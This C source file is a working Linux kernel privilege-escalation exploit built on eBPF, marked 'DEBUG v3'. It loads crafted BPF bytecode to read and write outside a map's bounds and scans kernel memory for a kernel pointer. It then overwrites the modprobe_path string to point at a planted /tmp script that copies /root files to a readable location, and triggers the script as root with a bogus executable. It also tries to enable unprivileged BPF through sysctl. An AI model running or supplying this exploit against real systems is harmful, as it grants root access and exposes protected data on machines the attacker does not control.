#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>
#include <errno.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;
char vlog[0x10000];

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    int r = bpf_(0, &a, sizeof(a));
    if (r < 0) printf("map_c: %d %s\n", errno, strerror(errno));
    return r;
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n, int verbose) {
    memset(vlog, 0, sizeof(vlog));
    union bpf_attr a = {
        .prog_type = 1,
        .insns = (uint64_t)p,
        .insn_cnt = n,
        .license = (uint64_t)"GPL",
        .log_level = verbose ? 2 : 0,
        .log_size = sizeof(vlog),
        .log_buf = (uint64_t)vlog
    };
    int r = bpf_(5, &a, sizeof(a));
    if (r < 0 && verbose) {
        printf("prog_l fail: %d %s\nLOG:\n%s\n", errno, strerror(errno), vlog);
    }
    return r;
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off, int verbose) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n, verbose);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n, 0);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off, 0);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

int main() {
    setbuf(stdout, NULL);
    setbuf(stderr, NULL);
    puts("=== DEBUG v3 ===");

    // Try enabling unprivileged BPF
    puts("[1] Trying sysctl...");
    system("cat /proc/sys/kernel/unprivileged_bpf_disabled");
    system("sysctl -w kernel.unprivileged_bpf_disabled=0 2>&1");
    system("cat /proc/sys/kernel/unprivileged_bpf_disabled");

    puts("[2] Creating map...");
    mfd = map_c();
    if (mfd < 0) { puts("FAIL map"); return 1; }
    printf("map fd=%d\n", mfd);

    puts("[3] Testing prog load with verbose log...");
    int fd = oob_read_prog(0, 1);
    printf("prog fd=%d\n", fd);
    if (fd < 0) {
        puts("BPF prog rejected!");
        return 1;
    }
    close(fd);

    puts("[4] Testing OOB read at offset 0...");
    uint64_t t0 = arb_read(0);
    printf("read(0) = 0x%lx\n", t0);

    puts("[5] Testing OOB read at offset -8...");
    uint64_t tm8 = arb_read(-8);
    printf("read(-8) = 0x%lx\n", tm8);

    puts("[6] Scanning for pointers...");
    for (int64_t off = -0x100; off < 0x100; off += 8) {
        uint64_t v = arb_read(off);
        if (v && v != 63) {
            printf("off=%4ld: 0x%016lx", off, v);
            if ((v >> 48) == 0xffff) printf(" [phys?]");
            if ((v >> 32) == 0xffffffff) printf(" [kern?]");
            printf("\n");
        }
    }

    puts("[7] Setup payload...");
    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'cat /root/* > /tmp/f' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/p");
    system("chmod +x /tmp/p");

    puts("[8] Looking for kernel ptr...");
    uint64_t kptr = 0;
    for (int64_t off = -0x200; off < 0; off += 8) {
        uint64_t v = arb_read(off);
        if ((v >> 32) == 0xffffffff && ((v >> 24) & 0xff) >= 0x80) {
            printf("kptr @%ld = 0x%lx\n", off, v);
            if (!kptr) kptr = v;
        }
    }
    if (!kptr) { puts("no kptr found"); return 1; }
    uint64_t kbase = kptr & ~0x1fffffULL;
    printf("kbase = 0x%lx\n", kbase);

    puts("[9] Searching for /sbin/modprobe...");
    int found = 0;
    int checked = 0;

    for (int64_t off = -0x1000 + 0x1e0; off >= -0x8000000 && !found; off -= 0x1000) {
        uint64_t v = arb_read(off);
        checked++;
        char *c = (char*)&v;
        if (c[0]=='/' && c[1]=='s' && c[2]=='b') {
            printf("FOUND @0x%lx: %.8s\n", (uint64_t)off, c);
            arb_write(off, 0x782f706d742fULL);
            system("/tmp/p 2>/dev/null");
            usleep(500000);
            system("cat /tmp/f");
            system("cat /root/*");
            found = 1;
        }
        if (checked % 4096 == 0) printf("checked %d (-%ldMB)\n", checked, (-off)/0x100000);
    }

    if (!found) {
        puts("Trying positive...");
        for (int64_t off = 0x1000 + 0x1e0; off <= 0x8000000 && !found; off += 0x1000) {
            uint64_t v = arb_read(off);
            checked++;
            char *c = (char*)&v;
            if (c[0]=='/' && c[1]=='s' && c[2]=='b') {
                printf("FOUND @0x%lx: %.8s\n", (uint64_t)off, c);
                arb_write(off, 0x782f706d742fULL);
                system("/tmp/p 2>/dev/null");
                usleep(500000);
                system("cat /tmp/f");
                found = 1;
            }
            if (checked % 4096 == 0) printf("checked %d (+%ldMB)\n", checked, off/0x100000);
        }
    }

    puts("Done");
    system("cat /tmp/f 2>/dev/null");
    return 0;
}
